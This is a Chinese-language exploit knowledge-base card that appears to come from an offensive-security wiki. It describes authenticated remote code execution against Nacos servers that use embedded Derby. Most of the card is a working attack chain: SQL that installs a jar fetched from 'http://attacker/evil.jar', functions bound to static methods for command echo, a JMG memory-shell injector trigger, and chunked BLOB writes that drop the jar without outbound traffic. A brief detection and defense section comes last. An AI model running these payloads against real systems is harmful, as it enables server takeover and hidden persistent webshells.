---
id: web-java-component-nacos-derby-authed-removal-jar-memshell
title: Nacos Derby 有 token 场景 RCE：removal 导入 SQL 装 jar + CREATE FUNCTION 回显命令，JMG 静态方法触发内存马，分块 BLOB 不出网写 jar
type: scenario
domain: web
path: web/java/component
technique: nacos-derby-authed-removal-install-jar-function-static-method-rce
tags:
- nacos
- java
- derby
- rce
- memshell
- sqlj
- component
cve:
- CVE-2021-29442
- CVE-2021-29441
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: 1.x <= 1.4.7; 2.x < 2.4.0
verification:
  verified_by: verifier-V1023
  verified_at: '2026-12-10T04:04:49+08:00'
  notes: 已对照原文与18张图片核对：derby 未授权查询(CVE-2021-29442)/@Secured 补丁/2.4.0 derbyOps 默认禁用、removal 导入 SQL(install_jar+SET_DATABASE_PROPERTY+CREATE FUNCTION EXTERNAL NAME Exec.exec)、derby select 回显 whoami=root、JMG 注入器 ch.qos.logback.w.HTMLUtil.gzipDecompress(X1F) 触发类初始化注入内存马（Godzilla 连接成功）、16336 hex 常量限制与 FILE_STORAGE 分块 BLOB+EXPORT_QUERY_LOBS_TO_EXTFILE 拼 jar 均与原文一致。dedup_review 成立：与既有 verified 卡 web-java-component-nacos-derby-removal-sqlj-install-jar-rce 相比，触发条件（有 token/鉴权绕过 vs standalone 未授权）、SQL 载荷（CREATE FUNCTION 绑静态方法回显 vs create type/ReflectUtils.defineClass）及 JMG 内存马、分块 BLOB 两项载荷技术均为新增，按“不同载荷可独立成卡”保留。affected_versions 原文明确 1.x<=1.4.7、2.x<2.4.0，保留。cve 收录 29442 与 UA 绕过 29441 有原文依据。未执行 PoC。
url: /docs/web/java/component/web-java-component-nacos-derby-authed-removal-jar-memshell/
draft: false
kb_aliases:
- Nacos Derby RCE 有 token
- Nacos removal derby 组合
- derby.database.classpath
- CREATE FUNCTION EXTERNAL NAME
- JMG gzipDecompress 内存马
- SYSCS_EXPORT_QUERY_LOBS_TO_EXTFILE 分块写 jar
---

## 一句话结论

Nacos 使用嵌入式 Derby 且攻击者已有 admin 权限（密码或借鉴权绕过拿到 token）时，`/nacos/v1/cs/ops/data/removal` 会把上传 SQL 文件的每一行交给 Derby 执行：用 `sqlj.install_jar` 装入恶意 jar、`SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY` 设置 `derby.database.classpath`、`CREATE FUNCTION ... EXTERNAL NAME '类.静态方法'` 绑定静态方法，再从 `/nacos/v1/cs/ops/derby` 的 SELECT 中调用该函数即触发命令执行并回显；同一原语可绑定 JMG 注入器的静态 `gzipDecompress` 触发任意内存马，或用分块 BLOB + `SYSCS_EXPORT_QUERY_LOBS_TO_EXTFILE` 不出网落 jar。

## 原理

- Derby 的 Java 例程机制：`sqlj.install_jar` 把 jar 安装进数据库，`derby.database.classpath` 把该 jar 加入数据库类路径，`CREATE FUNCTION/PROCEDURE ... LANGUAGE JAVA EXTERNAL NAME 'pkg.Class.method'` 把 SQL 例程映射到类中的 public static 方法（`PARAMETER STYLE JAVA`），调用例程即调用该方法。这是 Derby 官方扩展能力，本身不是漏洞；危害来自"能执行任意 Derby 语句"。
- Nacos 有两个 SQL 入口，组合后等价于任意 Derby 语句执行：`/nacos/v1/cs/ops/derby?sql=` 只放行 `select` 开头（CVE-2021-29442 的未授权查询入口；补丁只加了 `@Secured`，鉴权通过后仍可用），单靠 SELECT 无法执行 install_jar/CREATE FUNCTION；而 `/nacos/v1/cs/ops/data/removal` 接收 multipart SQL 文件并逐行执行（`DatabaseOperate.dataImport`），只校验嵌入式存储模式与 `@Secured(WRITE, nacos/admin)` 权限。于是 removal 负责"写"，derby 接口负责"调用"，两者都过了鉴权即可完成任意 Derby 语句执行。
- 为什么能回显命令：把恶意 jar 中 `exec(String cmd)` 绑定成函数，在 SELECT 里以列的形式调用 `S_EXAMPLE_xxx('cmd')`，函数返回值就是命令输出，随查询结果返回。
- 内存马的触发原理：JMG 生成的注入器类（原文为 `ch.qos.logback.w.HTMLUtil`）在构造函数/静态初始化里完成 listener 注册，类里还有 `public static byte[] gzipDecompress(byte[])`。把函数绑定到该静态方法并传入任意字节（如 `X'1F'`），Derby 调用静态方法前必须完成类初始化，构造函数随之执行 → 内存马注入；gzip 解压本身抛 `Not in GZIP format` 错误，恰好证明方法已被调用、目的已达。因此无需像早期 PoC 那样把内存马写死后重新编译加 exec 触发器，可直接注入任意 JMG 载荷（哥斯拉/冰蝎/蚁剑/Suo5）。
- 不出网落 jar：`SYSCS_UTIL.SYSCS_EXPORT_QUERY_LOBS_TO_EXTFILE(query, lobPath, colDelim, charDelim, codeset, filePath)` 把查询返回的 BLOB/CLOB 写入本地文件。把 jar 转 hex，用 `values cast(X'...' as blob)` 作为查询结果即可写出 jar，再 `sqlj.install_jar('/tmp/x.jar', ...)` 本地安装，全程无外连。
- 大小限制与绕过：Derby 的十六进制常量最长 16,336 位（官方 String limitations：Number of hex constant digits），hex 使体积翻倍 → 单条语句最多写约 8KB 的 jar，而哥斯拉/Suo5 内存马超过该体积。绕过方式：先 `CREATE TABLE` 带 BLOB 列，把 jar 的 hex 分片 `INSERT`，再用 `SYSCS_EXPORT_QUERY_LOBS_TO_EXTFILE` 查询 `SELECT file_data FROM FILE_STORAGE WHERE file_name='x.jar' ORDER BY id` 按序拼接写出完整 jar。
- 条件竞争：removal 导入存在上传临时文件竞态，常见 `File '...tmp' does not exist` 失败；需循环重发 payload 直到 `code:200`。另外使用 Derby 的 Nacos 部署较少（多数为 MySQL），若确认不是嵌入式 Derby，重试永远不会成功，应及时止损。

## 触发条件

- Nacos 以嵌入式 Derby 启动（standalone 默认，但生产多改为外部 MySQL），版本 2.x < 2.4.0 或 1.x <= 1.4.7（原文标记）。
- 攻击者已持有 admin 权限凭据，或可借鉴权绕过拿到 token（原文不出网 PoC 直接携带 `User-Agent: Nacos-Server`，即 CVE-2021-29441 类绕过）。
- `/nacos/v1/cs/ops/data/removal` 与 `/nacos/v1/cs/ops/derby` 可从攻击者网络访问；2.4.0 起 derby ops 默认禁用（`nacos.config.derby.ops.enabled=false`）。
- 仅用于授权测试。

## 利用步骤

1. 确认目标为嵌入式 Derby：removal 接口返回 `Limited to embedded storage mode` 说明不是嵌入式，无需继续。
2. 准备恶意 jar：简单命令执行类（`exec(String)` 返回命令输出），或 JMG 直接生成的注入器 jar（Tomcat 内存马）；出网场景 jar 托管到 HTTP，不出网场景 jar 转 hex 备用。
3. 编写 SQL 文件：`sqlj.install_jar` → `SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath', ...)` → `CREATE FUNCTION ... EXTERNAL NAME`。
4. `POST /nacos/v1/cs/ops/data/removal` 上传 SQL 文件，循环重试直到返回 `code:200`。
5. `GET /nacos/v1/cs/ops/derby?sql=select ...` 调用函数：命令执行变体直接回显结果；内存马变体传 `X'1F'`，返回 GZIP 错误即注入完成，之后用 JMG 客户端连接。
6. 不出网变体：先在 removal 里建 `FILE_STORAGE` 表并分片 INSERT hex，再 EXPORT 拼出完整 jar、本地 install_jar，最后同上调用。

## PoC

出网 + 函数回显骨架：

```sql
CALL sqlj.install_jar('http://attacker/evil.jar', 'NACOS.xxxxxxxx', 0)
CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath', 'NACOS.xxxxxxxx')
CREATE FUNCTION S_EXAMPLE_xxxxxxxx(PARAM VARCHAR(2000)) RETURNS VARCHAR(2000) PARAMETER STYLE JAVA NO SQL LANGUAGE JAVA EXTERNAL NAME 'test.poc.Example.exec'
```

```text
GET /nacos/v1/cs/ops/derby?sql=select * from (select count(*) as b, S_EXAMPLE_xxxxxxxx('whoami') as a from config_info) tmp /*ROWS FETCH NEXT*/
```

JMG 内存马变体（静态方法触发类初始化）：

```sql
CALL sqlj.install_jar('http://attacker/HTMLUtil.jar', 'NACOS.xxxxxxxx', 0)
CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath', 'NACOS.xxxxxxxx')
CREATE FUNCTION S_EXAMPLE_xxxxxxxx(PARAM CHAR(32) FOR BIT DATA) RETURNS CHAR(32) FOR BIT DATA PARAMETER STYLE JAVA NO SQL LANGUAGE JAVA EXTERNAL NAME 'ch.qos.logback.w.HTMLUtil.gzipDecompress'
```

调用时传 `X'1F'`；返回 `java.util.zip.ZipException: Not in GZIP format` 说明函数已执行、内存马已注入。

不出网分块写 jar（绕过 16,336 位 hex 常量限制）：

```sql
CREATE TABLE FILE_STORAGE (id INTEGER PRIMARY KEY, file_data BLOB, file_name VARCHAR(255));
INSERT INTO FILE_STORAGE (id, file_data, file_name) VALUES (1, CAST(X'<第一片hex>' AS BLOB), 'x.jar');
INSERT INTO FILE_STORAGE (id, file_data, file_name) VALUES (2, CAST(X'<第二片hex>' AS BLOB), 'x.jar');
CALL SYSCS_UTIL.SYSCS_EXPORT_QUERY_LOBS_TO_EXTFILE('SELECT file_data FROM FILE_STORAGE WHERE file_name = ''x.jar'' ORDER BY id', '/tmp/q.del', null, null, 'UTF-8', '/tmp/x.jar');
CALL sqlj.install_jar('/tmp/x.jar', 'NACOS.xxxxxxxx', 0);
```

## 变体与关联

- **未授权默认配置版同一接口家族**：[[web-java-component-nacos-derby-removal-sqlj-install-jar-rce]]（2.3.2 未授权 + `create type external`/`defineClass` 不出网）；本卡覆盖"需要 token"的场景，并补充 JMG 内存马与分块 BLOB 写 jar 两种载荷改造。
- **derby 查询入口与用户表导出**：[[web-java-component-nacos-derby-ops-unauth-sqli-user-dump]]（CVE-2021-29442）。
- **token 前提的绕过来源**：[[web-java-component-nacos-server-identity-header-auth-bypass]]、[[web-java-component-nacos-default-auth-disabled-user-admin]]、[[web-java-component-nacos-default-token-secret-key-jwt-forge]]。
- **数据库静态方法绑定同类思路**：[[web-java-component-h2-jre-only-create-alias-static-method-rce]]、[[web-java-component-hsqldb-call-static-method-rce]]。
- **内存马加载原理泛化**：任何"类加载/初始化即注入"的注入器（静态初始化注册 listener）都可作为 Derby 函数的触发目标，选公开静态方法时优先挑参数类型简单、必然报错也无妨的方法（如 `gzipDecompress`）。

## 检测与防御

- **检测**：`/nacos/v1/cs/ops/data/removal` 的 multipart 上传；SQL 中出现 `sqlj.install_jar`、`SYSCS_SET_DATABASE_PROPERTY`、`CREATE FUNCTION ... EXTERNAL NAME`、`SYSCS_EXPORT_QUERY_LOBS_TO_EXTFILE`、`FILE_STORAGE`；derby 接口查询出现自定义 `S_EXAMPLE_` 函数与 hex 常量；Nacos 进程异常子进程或陌生 listener。
- **防御**：升级到 2.4.0+（derby ops 默认禁用并收紧 SQL 范围）；开启 `nacos.core.auth.enabled=true` 并更换默认密钥、修复 UA 鉴权绕过；生产使用外部数据库/集群模式；8848 端口不暴露公网；对 derby/removal 路由做管理员级审计与告警。
